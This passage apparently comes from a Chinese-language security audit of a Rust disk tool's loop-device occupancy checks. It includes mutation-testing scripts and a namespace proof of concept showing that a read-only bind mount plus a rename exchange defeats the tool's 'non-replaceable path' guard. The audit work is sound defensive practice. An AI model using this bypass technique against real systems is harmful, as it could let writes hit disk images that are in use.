2) `Status` 失败“不查 sysfs”承诺失守：在 `Err(LoopBackingError::Status(error))` 分支（occupancy.rs:696）插入 `let _ = observe_backing(&name);`（读取 sysfs 观测但丢弃结果，返回的 Unknown 文案不变），测试 `loop_status_errors_return_unknown_without_consulting_sysfs`（1746 行）依然通过——该测试只断言返回 `why` 含 loop 名且不含子串 `backing_file`（1770-1773），未对 `observe_backing` 的调用次数设 0 断言（而 `image_occupancy_source` 已有可注入 `observe_backing` 闭包的接缝）。此外 `NonReplaceable` 的真实 `path_chain_manipulability`  syscall 链在默认测试中零覆盖：仓库单测临时目录归当前用户所有，非 root 测试走到 `dir_uid==euid` 短路为 `Replaceable`（root 测试走到 `euid==0`），跳过 `Idle` 测试（1981-2038）通过注入已构造的 `NonReplaceable` 枚举值测纯策略臂，虽有 `observe_calls==1` 防空循环但覆盖不到真实权限采集。次要弱断言包括 `assert_clean_unknown` 只检查 `!why.contains("  ")`（1792-1795）不核 Unknown 原因，core 测试 `!reason.phrase().contains("C-")`（loop_backing.rs:211）用魔数子串代替内标识规则。
影响：测试门禁本身不直接写目标字节（不可逆：不会），但它不能阻止未来补丁撤掉 `lstat` 身份复查或在 ioctl `Status` 失败路径引入 sysfs 读取/回退耦合后仍以全绿通过 CI；而本项目 AGENTS 要求测试钉住真实保证、名字描述行为。归因：第 1 项 `backing_path_identity_opens_regular_file_and_rechecks_path_identity`（及次要项中的 `assert_clean_unknown`、core 新测试）为本次新增或改名，其覆盖缺口由本次引入；第 2 项 `loop_status_errors_return_unknown_without_consulting_sysfs` 经 `git show 0dea665e:...` 比对在基线第 1658 行即已存在且函数体与 HEAD 逐字节相同（identical=True），属基线既有测试断言缺口——本次 Status 生产分支虽未改，但回退设计把“Status 失败不查 sysfs”作为关键安全前提，既有弱测试在该前提上仍守不住（变异 B 实测存活）。
```
- 证据：
  - read · src/platform/linux/occupancy.rs:1771 · 「!why.contains("backing_file"),」
  - read · src/platform/linux/occupancy.rs:1792 · 「fn assert_clean_unknown(occ: Occupancy) -> bool {」
  - read · src/platform/linux/occupancy.rs:1824 · 「for kind in [io::ErrorKind::NotFound, io::ErrorKind::PermissionDenied] {」
  - read · src/platform/linux/occupancy.rs:531-536 · 引文原文：
```
    let Ok(lstat_now) = std::fs::symlink_metadata(p) else {
        return UnopenableLoopBacking::IdentityUnresolved;
    };
    if lstat_now.file_type().is_symlink() || lstat_now.dev() != dev || lstat_now.ino() != ino {
        return UnopenableLoopBacking::IdentityUnresolved;
    }
```
  - read · src/platform/linux/occupancy.rs:696-703 · 引文原文：
```
            Err(LoopBackingError::Status(error)) => {
                return Ok(Occupancy::Unknown {
                    why: format!(
                        "cannot read loop status of {name} (LOOP_GET_STATUS64 failed: {error}); \
                         the loop mapping cannot be proven unrelated to {}",
                        path.display()
                    ),
                });
```
  - read · src/platform/linux/occupancy.rs:1916-1939 · 引文原文：
```
    fn backing_path_identity_opens_regular_file_and_rechecks_path_identity() {
        let root = temporary_root("loop-backing-handle-identity");
        let file = root.join("backing.img");
        std::fs::write(&file, vec![0u8; 4096]).expect("backing 文件可写");
        let meta = std::fs::metadata(&file).expect("metadata 可读");
        assert_eq!(
            observe_backing_path_identity(&file),
            UnopenableLoopBacking::IdentityResolved {
                dev: meta.dev(),
                ino: meta.ino(),
                replaceable: PathReplaceability::Replaceable,
            }
        );
        assert_eq!(
            path_chain_manipulability(&file),
            PathReplaceability::Replaceable,
            "测试临时目录属于当前 euid，祖先目录链必须判为可操纵"
        );
        assert!(matches!(
            observe_backing_path_identity(std::path::Path::new("relative-backing.img")),
            UnopenableLoopBacking::IdentityUnresolved
        ));
        std::fs::remove_dir_all(&root).expect("清理临时根");
    }
```
  - read · src/platform/linux/occupancy.rs:1995-2024 · 引文原文：
```
        let probe_with_replaceability = |replaceable| {
            let observe_calls = Cell::new(0usize);
            let occupancy = image_occupancy_source(
                &sysfs,
                &swaps,
                OccupancySource::Path(&image),
                file_identity(&image),
                false,
                |_| {
                    Err(LoopBackingError::NodeUnopenable(io::Error::new(
                        io::ErrorKind::PermissionDenied,
                        "cannot open loop node",
                    )))
                },
                |_| {
                    observe_calls.set(observe_calls.get() + 1);
                    UnopenableLoopBacking::IdentityResolved {
                        dev: other_meta.dev(),
                        ino: other_meta.ino(),
                        replaceable,
                    }
                },
            )
            .expect("占用探测返回 Ok");
            assert_eq!(
                observe_calls.get(),
                1,
                "测试必须真实枚举到 loop9 并调用一次回退观测，否则是空测"
            );
            occupancy
```
  - read · crates/core/src/policy/loop_backing.rs:204-212 · 引文原文：
```
        for reason in [
            LoopUnknownReason::AttributeUnreadable,
            LoopUnknownReason::IdentityUnresolved,
            LoopUnknownReason::PathReplaceable,
            LoopUnknownReason::ReplaceabilityUnknown,
        ] {
            assert!(!reason.phrase().is_empty());
            assert!(!reason.phrase().contains("C-"));
        }
```
  - run · `/tmp/diskedit-audit-scaffold/run_test_gate_mutants.sh /workspace` · exit 0 · 脚本 exit 0，输出原文： test result: ok. 42 passed; 0 failed; 0 ignored; 0 measured; 763 filtered out; finished in 0.17s test result: ok. 42 passed; 0 failed; 0 ignored; 0 measured; 763 filtered out; finished in 0.17s MUTANT_EXITS A=0 B=0
  - repro · 步骤原文：
```
运行随附自包含脚本：bash run_test_gate_mutants.sh /workspace
脚本复制对象源到一次性 mktemp 目录并使用独立 CARGO_TARGET_DIR；先在副本 occupancy.rs 中精确替换 534 行条件去掉 dev/ino 比较，跑 `cargo test --offline --lib occupancy`；再从原始文件恢复并只在 `Status` 分支插入 `let _ = observe_backing(&name);`，再跑同一测试集。脚本检查两次退出码都为 0（变异存活）才返回 0，临时目录由 trap 清理。
```
结果：两次 cargo test 均退出码 0，`test result: ok. 42 passed; 0 failed; ...`；在变异 A 日志中 `backing_path_identity_opens_regular_file_and_rechecks_path_identity ... ok`，在变异 B 日志中 `loop_status_errors_return_unknown_without_consulting_sysfs ... ok`。
预期判据：当前（门禁存在缺口）：两个违反测试名/文档承诺的变异体都保持测试全绿、脚本 exit 0。改进测试门禁后：变异 A 应使验证 open/lstat 身份失配拒绝的测试失败，变异 B 应使注入 `observe_backing` 计数闭包并断言调用 0 次的测试失败（两次 cargo test 预期非零退出，包装脚本按‘测试能杀变异’预期判定）。
文件快照：run_test_gate_mutants.sh
```
#!/usr/bin/env bash
# Replays two surviving mutants against the occupancy unit suite in isolated temp dirs.
set -u
SRC_ROOT="${1:-/workspace}"
WORK="$(mktemp -d /tmp/diskedit-mut-verify.XXXXXX)"
cleanup() { rm -rf "$WORK"; }
trap cleanup EXIT
mkdir -p "$WORK/src"
tar -C "$SRC_ROOT" --exclude='./.git' --exclude='./target' --exclude='./Cargo.lock' --exclude='./tmp' -cf - . | tar -C "$WORK/src" -xf - || exit 90
[ ! -f "$SRC_ROOT/Cargo.lock" ] || cp "$SRC_ROOT/Cargo.lock" "$WORK/src/Cargo.lock"
export CARGO_TARGET_DIR="$WORK/target"
cd "$WORK/src" || exit 91

python3 - <<'PYEOF' || exit 92
from pathlib import Path
p = Path('src/platform/linux/occupancy.rs'); s = p.read_text()
old = 'if lstat_now.file_type().is_symlink() || lstat_now.dev() != dev || lstat_now.ino() != ino {'
assert s.count(old) == 1
p.write_text(s.replace(old, 'if lstat_now.file_type().is_symlink() {'))
PYEOF
cargo test --offline --lib occupancy -- --nocapture > "$WORK/mutantA.log" 2>&1
rcA=$?

python3 - "$SRC_ROOT" <<'PYEOF' || exit 93
from pathlib import Path
import sys
orig = (Path(sys.argv[1]) / 'src/platform/linux/occupancy.rs').read_text()
p = Path('src/platform/linux/occupancy.rs')
old = """            Err(LoopBackingError::Status(error)) => {
                return Ok(Occupancy::Unknown {"""
assert orig.count(old) == 1
new = """            Err(LoopBackingError::Status(error)) => {
                let _ = observe_backing(&name);
                return Ok(Occupancy::Unknown {"""
p.write_text(orig.replace(old, new))
PYEOF
cargo test --offline --lib occupancy -- --nocapture > "$WORK/mutantB.log" 2>&1
rcB=$?

echo "=== Mutant A (drop lstat dev/ino comparison) ==="
grep 'test result:' "$WORK/mutantA.log" | tail -n 1
grep -E 'rechecks_path_identity|loop_status_errors_return_unknown' "$WORK/mutantA.log" || true
echo "=== Mutant B (Status branch calls observe_backing, discards result) ==="
grep 'test result:' "$WORK/mutantB.log" | tail -n 1
grep -E 'rechecks_path_identity|loop_status_errors_return_unknown' "$WORK/mutantB.log" || true
echo "MUTANT_EXITS A=$rcA B=$rcB"
[ "$rcA" -eq 0 ] && [ "$rcB" -eq 0 ]

```
  - run · `python3 -c 'import subprocess; b=subprocess.check_output(["git","show","0dea665eabac5026f954eac4f5db31b7f4a34483:src/platform/linux/occupancy.rs"],text=True); h=open("src/platform/linux/occupancy.rs").read(); f="    fn loop_status_errors_return_unknown_without_consulting_sysfs() {"; e=lambda s: s[s.index(f):s.index("\n    #[test]",s.index(f))]; print("baseline_line=", b[:b.index(f)].count(chr(10))+1, "identical=", e(b)==e(h))'` · exit 0 · 主审回源实测输出 `baseline_line= 1658 identical= True`，证实 `loop_status_errors_return_unknown_without_consulting_sysfs` 在基线已存在且函数体逐字节未变，第 2 项测试归因据此修订。
  - testimony · 独立证伪复核（独立上下文代理，falsification 判定表 C-008 行；主审已核其归因证伪并用上方 git show 比对亲自确认） · 独立复核在 /tmp 副本额外实测：变异 A（删 534 行 dev/ino 比较）与变异 B（696 行插入丢弃结果的 observe_backing）不仅 `cargo test --offline --lib occupancy` 42/42 全绿（exit 0），跑全量 `cargo test --offline --lib` 也均 805 passed、exit 0；并以非 root uid=1000,gid=1000 直接运行测试二进制（独立可写 TMPDIR）clean/mutA/mutB 三者均 42/42 全绿。
- 反方：最强反方：代码当前 534 行与 696 行的真实实现是正确的（主审已核），测试缺口只是未来回归风险而非现行功能漏洞；且 534 行若被删掉，跨模块代码审查或安全测试仍可能发现。反方成立在“非现行直接写盘缺陷”，故本条严格定位为 `test_gate` 作用面与测试证据缺口，不声称现有 `Status` 逻辑会误放行；但变异体实测证明当前测试套件确实守不住名字与文档声称的不变量。
- 推翻条件：若在干净 HEAD 上分别应用上述两个变异体（删除 534 行 dev/ino 比较；在 696 行插入 `let _ = observe_backing(&name);`），任一 `cargo test --offline --lib occupancy` 返回非零退出码且失败测试恰为对应不变量测试，则“现有测试全绿存活”主张被推翻。
- 挂根：无；挂根缺口：测试断言缺口已定位并经两个变异体实测确认，但对象测试代码未修改；缺少注入时序失配与 `observe_backing` 调用次数计数的安全回归测试落地及变异复跑关闭证据。
- 记录者：主审 · 作用面：test_gate

### C-028 · finding · active
- 所属格：S-009
- 陈述：事实 → 影响（独立于 C-002 的 `AT_EACCESS` 可修复项）：`path_chain_manipulability` 在 `libc::access(W_OK)` 失败时把 `EROFS`（只读文件系统/只读挂载标志导致的写拒绝，非“本用户对该目录项无替换权”的证明）与 `EACCES`/`EPERM` 一并映射为 `AncestorAccess::NotWritable`（occupancy.rs:569-570），于是当目录非当前 euid 所有时 `directory_entry_manipulable` 返回 `Some(false)` 并把目录链聚合为 `NonReplaceable`（577 行、loop_backing.rs:64）。然而 `EROFS` 只说明“经由当前这条挂载路径不可写”，同一个目录 inode 经另一条 `rw` 挂载路径（或另一挂载命名空间中的 `rw` 挂载）对同一用户仍是可写、可改名的。主审已在私有 user+mount namespace 用真实生产函数实测：对 mode 0777、root 属主的目录做 `ro` bind mount，其上层链为 root 0755（`base`、`/srv`、`/` 均为 EACCES）时，euid=1000 读者在 `ro` 路径上得到 `path_chain_manipulability == NonReplaceable`，而同一进程对同一目录经 `rw` 别名路径执行 `renameat2(RENAME_EXCHANGE)` 成功返回 0，交换后 `ro` 路径 `observe_backing_path_identity` 解析出的 inode 从 4 变为 5，交换前后 `path_chain_manipulability` 均报 `NonReplaceable`；且测试内实测 `faccessat(..., AT_EACCESS)` 同样返回 `-1/EROFS`，证明把 C-002 修成 `AT_EACCESS` 也不能消除这一支。影响：当 sysfs `backing_file` 解析路径落在这种 `ro` 挂载链下（且节点不可打开进入回退），代码会把一个当前用户随时可通过 `rw` 别名替换目录项的路径当作“不可替换”的 `IdentityResolved` 非目标身份依据（在 occupancy.rs:709-712 排除 loop 并导向 `Idle`），破坏 `NonReplaceable` 注释（544-548 行“不可被当前用户操纵”）的事实含义。
- 证据：
  - read · src/platform/linux/occupancy.rs:565 · 「if unsafe { libc::access(c_dir.as_ptr(), libc::W_OK) } == 0 {」
  - read · src/platform/linux/occupancy.rs:569 · 「Some(libc::EACCES) | Some(libc::EROFS) | Some(libc::EPERM) => {」
  - read · src/platform/linux/occupancy.rs:577 · 「directory_entry_manipulable(euid, meta.uid(), access),」
  - run · `/tmp/diskedit-audit-scaffold/run_ero_repro.sh /workspace` · exit 0 · 脚本复制 /workspace 到一次性构建目录编译真实生产代码并在私有 user+mount namespace 中实测（脚本整体 exit 0，内嵌 Rust 测试 `1 passed; 0 failed` exit 0，namespace 驱动 `NAMESPACE_DRIVER_RC= 0`）。输出原文：`[ERO] path_chain_manipulability(ro path) = NonReplaceable`、`[ERO] observe_backing_path_identity before exchange = IdentityResolved { dev: 55, ino: 4, replaceable: NonReplaceable }`、同一 euid=1000 进程经 rw 别名路径 `renameat2(RENAME_EXCHANGE)` 返回 0 后 `[ERO] after exchange chain = NonReplaceable, obs = IdentityResolved { dev: 55, ino: 5, replaceable: NonReplaceable }`、`[ERO] image_occupancy_source with ro-chain NonReplaceable decoy backing = Idle`。完整日志 /tmp/diskedit-audit-scaffold/ero-repro.log。
  - repro · 步骤原文：
```
以 root 在 Linux 执行（需允许创建 user namespace 并在其中挂 tmpfs，脚本内部自行 `unshare(CLONE_NEWUSER|CLONE_NEWNS)` 并先 `mount -o make-rprivate /`；全程只挂载自建 tmpfs 与自身 bind mount，绝不触碰任何真实 loop 块设备或初始 mount namespace）：

bash run_ero_repro.sh /workspace

脚本自动完成：(1) 复制对象源码到临时构建目录并在 occupancy.rs 末尾追加测试模块（调真实 `path_chain_manipulability`、`observe_backing_path_identity`、`observe_sysfs_backing`、`image_occupancy_source`）；(2) `cargo test --offline --lib --no-run` 编译测试二进制；(3) fork 子进程 unshare 新 user+mount namespace，由父进程（初始 user namespace root）写 uid_map/gid_map 映射 0 与 1000，在私有命名空间内把 tmpfs 挂到 `/srv/de_ero_base_<pid>`（chmod 0755 root），建 mode 0777 的 `rwdir` 并 bind mount 到 `ro_mnt` 后 remount 为只读（MS_BIND|MS_REMOUNT|MS_RDONLY）；(4) 以 euid=egid=1000（无补充组）运行生产代码测试：断言 `ro_mnt` 上 `access(W_OK)` 与 `faccessat(AT_EACCESS)` 均失败且 errno 为 `EROFS`，`path_chain_manipulability` 判 `NonReplaceable`，同时 `rwdir` 上 `access(W_OK)=0`，再经 `rwdir` 路径对 `img`/`other.img` 做真实 `renameat2(RENAME_EXCHANGE)` 并断言 `ro_mnt/img` 解析出的 inode 确实改变而 chain 仍为 `NonReplaceable`，最后断言 `image_occupancy_source`（注入 NodeUnopenable）对 ro 链上非目标身份跳过该 loop 返回 `Occupancy::Idle`。(5) 子进程退出销毁私有挂载命名空间，父进程删除 `/srv` 临时目录。完整脚本见 files 快照。
```
结果：实测退出码 0（连续两次运行均通过）：Rust 测试 1 passed / 0 failed（exit 0），日志依次打印 `path_chain_manipulability(ro path) = NonReplaceable`、`before exchange ... ino: 4, replaceable: NonReplaceable`、`after exchange chain = NonReplaceable, obs = IdentityResolved { ..., ino: 5, replaceable: NonReplaceable }`（ino 由 4 变 5 证明目录项 inode 实际被换）、`image_occupancy_source ... = Idle`；测试内部同时断言了 `access` 与 `AT_EACCESS` 在该 ro bind mount 上均返回 `EROFS`。运行后 `ls -la /srv` 只剩 `.` 与 `..`，无挂载或目录残留。
预期判据：未修代码：`ro` bind mount 目录（mode 0777）因 `EROFS` 被判 `NotWritable` 进而 `NonReplaceable`，而同一 euid 可经 `rw` 别名路径改名交换其中目录项并改变 ro 路径解析 inode，`image_occupancy_source` 按不同 NonReplaceable 身份跳过 loop 返回 Idle。
文件快照：run_ero_repro.sh
```
#!/usr/bin/env bash
# Self-contained proof of EROFS->NotWritable misclassification independent of AT_EACCESS.
# All mounts live only inside a private user+mount namespace; only ordinary files/tmpfs; no loop devices.
set -eu
SRC_ROOT="${1:-/workspace}"
WORK="${ERO_WORK_DIR:-/tmp/diskedit-ero-work}"
mkdir -p "$WORK/src"
chmod 0755 "$WORK"
cleanup() { rm -rf "$WORK/src"; }
trap cleanup EXIT
tar -C "$SRC_ROOT" --exclude='./.git' --exclude='./target' --exclude='./Cargo.lock' --exclude='./tmp' -cf - . | tar -C "$WORK/src" -xf -
[ ! -f "$SRC_ROOT/Cargo.lock" ] || cp "$SRC_ROOT/Cargo.lock" "$WORK/src/Cargo.lock"

cat >> "$WORK/src/src/platform/linux/occupancy.rs" <<'RS_EOF'

#[cfg(test)]
mod ero_independent_tests {
    use super::*;
    use std::ffi::CString;

    #[test]
    fn ro_bind_mount_yields_nonreplaceable_while_rw_alias_renames_entry() {
        let base = std::path::PathBuf::from(std::env::var("ERO_BASE").expect("ERO_BASE"));
        assert_eq!(unsafe { libc::geteuid() }, 1000);
        let rw_dir = base.join("rwdir");
        let ro_dir = base.join("ro_mnt");
        let p_ro = ro_dir.join("img");

        // Production path-chain classification on the ro-bind-mount path:
        let chain = path_chain_manipulability(&p_ro);
        eprintln!("[ERO] path_chain_manipulability(ro path) = {chain:?}");
        assert_eq!(chain, PathReplaceability::NonReplaceable);

        // Same syscall result under AT_EACCESS (proves C-002's AT_EACCESS fix does not touch EROFS arm):
        let c_ro = CString::new(ro_dir.as_os_str().as_bytes()).unwrap();
        assert_eq!(unsafe { libc::access(c_ro.as_ptr(), libc::W_OK) }, -1);
        assert_eq!(io::Error::last_os_error().raw_os_error(), Some(libc::EROFS));
        assert_eq!(unsafe { libc::faccessat(libc::AT_FDCWD, c_ro.as_ptr(), libc::W_OK, libc::AT_EACCESS) }, -1);
        assert_eq!(io::Error::last_os_error().raw_os_error(), Some(libc::EROFS));

        // Same rw directory through its original rw mount path is writable and rename-able by this euid 1000:
        let c_rw = CString::new(rw_dir.as_os_str().as_bytes()).unwrap();
        assert_eq!(unsafe { libc::access(c_rw.as_ptr(), libc::W_OK) }, 0);

        let before = observe_backing_path_identity(&p_ro);
        eprintln!("[ERO] observe_backing_path_identity before exchange = {before:?}");
        let UnopenableLoopBacking::IdentityResolved { ino: ino_before, replaceable: PathReplaceability::NonReplaceable, .. } = before else {
            panic!("expected IdentityResolved NonReplaceable, got {before:?}");
        };

        // Real exchange of directory entries through the rw alias (same directory inode as ro_dir):
        let a = CString::new(rw_dir.join("img").as_os_str().as_bytes()).unwrap();
        let b = CString::new(rw_dir.join("other.img").as_os_str().as_bytes()).unwrap();
        let rc = unsafe { libc::syscall(libc::SYS_renameat2, libc::AT_FDCWD, a.as_ptr(), libc::AT_FDCWD, b.as_ptr(), libc::RENAME_EXCHANGE as libc::c_uint) };
        assert_eq!(rc as libc::c_long, 0, "renameat2 exchange via rw alias failed: {}", io::Error::last_os_error());

        let after_chain = path_chain_manipulability(&p_ro);
        let after = observe_backing_path_identity(&p_ro);
        eprintln!("[ERO] after exchange chain = {after_chain:?}, obs = {after:?}");
        assert_eq!(after_chain, PathReplaceability::NonReplaceable);
        let UnopenableLoopBacking::IdentityResolved { ino: ino_after, .. } = after else {
            panic!("expected IdentityResolved after exchange, got {after:?}");
        };
        assert_ne!(ino_before, ino_after, "directory entry inode at ro path actually changed despite NonReplaceable label");

        // End-to-end loop fallback skip: loop node unopenable, sysfs string on ro chain resolves to decoy != target T:
        let target = base.join("target.img");
        let target_id = (std::fs::metadata(&target).unwrap().dev(), std::fs::metadata(&target).unwrap().ino());
        let obs_now = observe_sysfs_backing(&base.join("sysfs"), "loop7");
        let sysfs = base.join("sysfs");
        let swaps = base.join("swaps");
        let occ = image_occupancy_source(
            &sysfs, &swaps, OccupancySource::Path(&target), target_id, false,
            |_| Err(LoopBackingError::NodeUnopenable(io::Error::from_raw_os_error(libc::EACCES))),
            |_| obs_now.clone(),
        ).unwrap();
        eprintln!("[ERO] image_occupancy_source with ro-chain NonReplaceable decoy backing = {occ:?}");
        assert!(matches!(occ, Occupancy::Idle), "expected Idle skip for different NonReplaceable identity, got {occ:?}");
    }
}
RS_EOF

cd "$WORK/src"
export CARGO_TARGET_DIR="$WORK/target"
cargo test --offline --lib --no-run --message-format=json > "$WORK/build.jsonl" 2> "$WORK/build.err" || { cat "$WORK/build.err" >&2; exit 21; }
BIN="$(python3 -c 'import json
for line in open("'"$WORK"'/build.jsonl"):
    try: o=json.loads(line)
    except: continue
    if o.get("reason")=="compiler-artifact" and o.get("profile",{}).get("test") and o.get("executable"):
        print(o["target"].get("name"), o["executable"], file=sys.stderr) if False else None
import sys
cands=[]
for line in open("'"$WORK"'/build.jsonl"):
    try: o=json.loads(line)
    except: continue
    if o.get("reason")=="compiler-artifact" and o.get("profile",{}).get("test") and o.get("executable"):
        t=o.get("target",{})
        if t.get("kind")==["lib"] or t.get("name") in ("DiskEdit","diskedit"):
            cands.append(o["executable"])
print(cands[-1] if cands else "")' )"
[ -n "$BIN" ] && [ -x "$BIN" ] || { echo "no test binary found"; exit 20; }
echo "TEST_BINARY=$BIN"

python3 - "$BIN" <<'PYEOF'
import ctypes, os, sys, tempfile, shutil

bin_path = sys.argv[1]
libc = ctypes.CDLL(None, use_errno=True)
libc.unshare.argtypes=[ctypes.c_int]
libc.mount.argtypes=[ctypes.c_char_p, ctypes.c_char_p, ctypes.c_char_p, ctypes.c_ulong, ctypes.c_char_p]
libc.mount.restype=ctypes.c_long

a_r,a_w=os.pipe(); b_r,b_w=os.pipe()
base_host = f"/srv/de_ero_base_{os.getpid()}"
if os.path.exists(base_host): shutil.rmtree(base_host)
os.makedirs(base_host, mode=0o755)
os.chmod(base_host, 0o755)

pid=os.fork()
if pid==0:
    os.close(a_r); os.close(b_w)
    try:
        if libc.unshare(0x10000000 | 0x00020000) != 0:
            raise RuntimeError("unshare: "+os.strerror(ctypes.get_errno()))
        # Make mount propagation private recursively before mounting anything
        if libc.mount(None, b"/", None, 0x40000|0x4000, None) != 0:
            raise RuntimeError("make-rprivate / failed: "+os.strerror(ctypes.get_errno()))
        os.write(a_w, b"U")
        if os.read(b_r,1) != b"g":
            raise RuntimeError("no map ack")
        if libc.mount(b"tmpfs", base_host.encode(), b"tmpfs", 0, b"size=8m") != 0:
            raise RuntimeError("tmpfs mount: "+os.strerror(ctypes.get_errno()))
        os.chmod(base_host, 0o755)
        rwd=base_host+"/rwdir"; rod=base_host+"/ro_mnt"
        os.makedirs(rwd, exist_ok=True); os.chmod(rwd, 0o777)
        os.makedirs(rod, exist_ok=True)
        for n,f in (("img",b"A"*4096),("other.img",b"B"*4096),("target.img",b"T"*4096)):
            open(rwd+"/"+n,"wb").write(f)
            os.chmod(rwd+"/"+n, 0o666)
        if libc.mount(rwd.encode(), rod.encode(), None, 0x1000, None) != 0:
            raise RuntimeError("bind mount: "+os.strerror(ctypes.get_errno()))
        if libc.mount(None, rod.encode(), None, 0x1000|0x20|0x1, None) != 0:
            raise RuntimeError("remount ro: "+os.strerror(ctypes.get_errno()))
        # target.img also placed outside rwdir? keep separate inode via base/target2: use rwdir/target.img as target (same dir, different inode from img)
        # Simpler: make fake sysfs point to ro_mnt/img (currently inode of 'img'), target = base/target.img distinct inode:
        os.rename(rwd+"/target.img", base_host+"/target.img")
        os.makedirs(base_host+"/sysfs/block/loop7/loop", exist_ok=True)
        open(base_host+"/sysfs/block/loop7/loop/backing_file","w").write(rod+"/img\n")
        open(base_host+"/swaps","w").write("Filename Type Size Used Priority\n")
        # Fake sysfs files live under base (0755 root), readable by uid 1000
        env=dict(os.environ, ERO_BASE=base_host)
        def demote():
            os.setgroups([])
            os.setresgid(1000,1000,1000)
            os.setresuid(1000,1000,1000)
        import subprocess
        r=subprocess.run([bin_path, "platform::linux::occupancy::ero_independent_tests::ro_bind_mount_yields_nonreplaceable_while_rw_alias_renames_entry", "--exact", "--nocapture", "--test-threads=1"], env=env, preexec_fn=demote, capture_output=True, text=True)
        print(r.stdout, end="")
        print(r.stderr, end="")
        print("RUST_TEST_RC=", r.returncode)
        os._exit(0 if r.returncode==0 else 30)
    except Exception as e:
        import traceback; traceback.print_exc(); os._exit(50)

os.close(a_w); os.close(b_r)
rc=1
try:
    assert os.read(a_r,1)==b"U"
    for name,data in (("setgroups","deny"),):
        pass
    # Do not write 'deny' to setgroups so child demote() can call setgroups([]).
    open(f"/proc/{pid}/uid_map","w").write("0 0 1\n1000 1000 1\n")
    open(f"/proc/{pid}/gid_map","w").write("0 0 1\n1000 1000 1\n")
    os.write(b_w,b"g")
finally:
    _,st=os.waitpid(pid,0)
    rc=os.waitstatus_to_exitcode(st)
    print("NAMESPACE_DRIVER_RC=", rc)
    shutil.rmtree(base_host, ignore_errors=True)
sys.exit(0 if rc==0 else 1)
PYEOF

```
- 反方：最强反方：本测试中的假 `backing_file` 字符串是主审写入的 ro 路径，没有绑定真实内核 loop 来证明内核会把一条指向 D 的 ro 路径字符串交给 T；而且现实普通服务器很少同时把 backing 祖先目录以 `ro` bind 形式放在字符串路径里又另留可写的 `rw` 别名。反方削弱的是“无其它条件即可在默认部署触发”的普遍性（因此 surface 标 deployment_dependent、未声称真实 loop 端到端写盘），但削弱不了两个已实测事实：(1) `path_chain_manipulability` 对自己声称要回答的“当前用户能否操纵该目录项”给出了事实错误的 `NonReplaceable` 答案（同一 euid 当场 rename 成功且改变了该路径 inode）；(2) 若 `backing_file` 字符串因挂载/命名空间差异指向 ro 别名路径或第三方在 rw 别名上配合交换，现有 `AT_EACCESS` 修复完全守不住这一支。
- 推翻条件：若在满足上述私有命名空间布局（ro bind mount 目录 mode 0777 root 属主、上层祖先 root 0755、读者 euid=1000）时，`path_chain_manipulability` 实测返回的不是 `NonReplaceable`；或同一进程对 `rwdir` 别名路径的 `renameat2(RENAME_EXCHANGE)` 返回非 0；或把 `libc::access` 替换为 `faccessat(AT_EACCESS)` 后该 ro 链不再判 `NonReplaceable`，则本结论被推翻。
- 挂根：无；挂根缺口：根因未在代码中关闭：`path_chain_manipulability` 仍将单路径单时点的挂载可写性检查（含 `EROFS` 映射）等同于目录项替换不可变证明，未识别同一目录 inode 其它可写挂载别名的存在；对象源码未修改，真实 loop 的 `backing_file` 在此挂载组合下的端到端原始字符串也未读取验证。
- 记录者：主审 · 作用面：deployment_dependent

### C-001 · boundary · active
- 所属格：S-011
- 陈述：行为变更边界（本提交相对精确基线 `0dea665e` 改变的允许范围）：loop 回退的入口边界是“只有打开 `/dev/<name>` 节点失败（`LoopBackingError::NodeUnopenable`）才进入 sysfs `backing_file` 观测”，节点已打开但 `LOOP_GET_STATUS64` 返回非 `ENXIO` 错误的 `Status` 分支保持基线原样（occupancy.rs:696-704 立即返回 `Occupancy::Unknown`，不调用 `observe_backing`）。在节点不可打开边界之内，本提交把基线对非空 `backing_file` 一律给 `Unknown` 的行为放宽出一个新的放行边界：当 `classify_unopenable_loop_backing` 给出 `LoopFallback::Identity(dev, ino)` 且 `(dev, ino) != target_identity` 时，`image_occupancy_source` 在第 709-712 行执行 `continue` 跳过该 loop（其余来源均无占用时可判 `Occupancy::Idle`）。因此，这条新放行边界成立的全部安全前提都集中在 `LoopFallback::Identity` 的产生条件上：句柄 `(dev, ino)` 确为内核当前 loop 绑定的 backing 身份、且祖先链对当前写者不可替换。
- 证据：
  - read · src/platform/linux/occupancy.rs:687-725 · 引文原文：
```
        match read_loop_identity(&name) {
            Ok(LoopBacking::Unbound) => continue,
            Ok(LoopBacking::Identity(dev, ino)) => {
                if !same_file_identity(target_identity, (dev, ino)) {
                    // 已打开 loop 节点的内核映射身份是活动绑定的直接事实；只有不相等才能
                    // 证明该 loop 与目标不是同一个文件。
                    continue;
                }
            }
            Err(LoopBackingError::Status(error)) => {
                return Ok(Occupancy::Unknown {
                    why: format!(
                        "cannot read loop status of {name} (LOOP_GET_STATUS64 failed: {error}); \
                         the loop mapping cannot be proven unrelated to {}",
                        path.display()
                    ),
                });
            }
            Err(LoopBackingError::NodeUnopenable(error)) => {
                let obs = observe_backing(&name);
                match classify_unopenable_loop_backing(&obs, target_identity) {
                    LoopFallback::Unbound => continue,
                    LoopFallback::Identity(dev, ino) => {
                        if !same_file_identity(target_identity, (dev, ino)) {
                            continue;
                        }
                    }
                    LoopFallback::Unknown(reason) => {
                        return Ok(Occupancy::Unknown {
                            why: format!(
                                "loop {name} cannot be opened ({error}) and occupancy of {} \
                                 cannot be ruled out: {}",
                                path.display(),
                                reason.phrase()
                            ),
                        });
                    }
                }
            }
```
  - read · crates/core/src/policy/loop_backing.rs:101-126 · 引文原文：
```
pub fn classify_unopenable_loop_backing(
    obs: &UnopenableLoopBacking,
    target: (u64, u64),
) -> LoopFallback {
    match obs {
        UnopenableLoopBacking::AttributeUnreadable => {
            LoopFallback::Unknown(LoopUnknownReason::AttributeUnreadable)
        }
        UnopenableLoopBacking::Unbound => LoopFallback::Unbound,
        UnopenableLoopBacking::IdentityUnresolved => {
            LoopFallback::Unknown(LoopUnknownReason::IdentityUnresolved)
        }
        UnopenableLoopBacking::IdentityResolved {
            dev,
            ino,
            replaceable,
        } => {
            if (*dev, *ino) == target || *replaceable == PathReplaceability::NonReplaceable {
                LoopFallback::Identity(*dev, *ino)
            } else if *replaceable == PathReplaceability::Replaceable {
                LoopFallback::Unknown(LoopUnknownReason::PathReplaceable)
            } else {
                LoopFallback::Unknown(LoopUnknownReason::ReplaceabilityUnknown)
            }
        }
    }
```
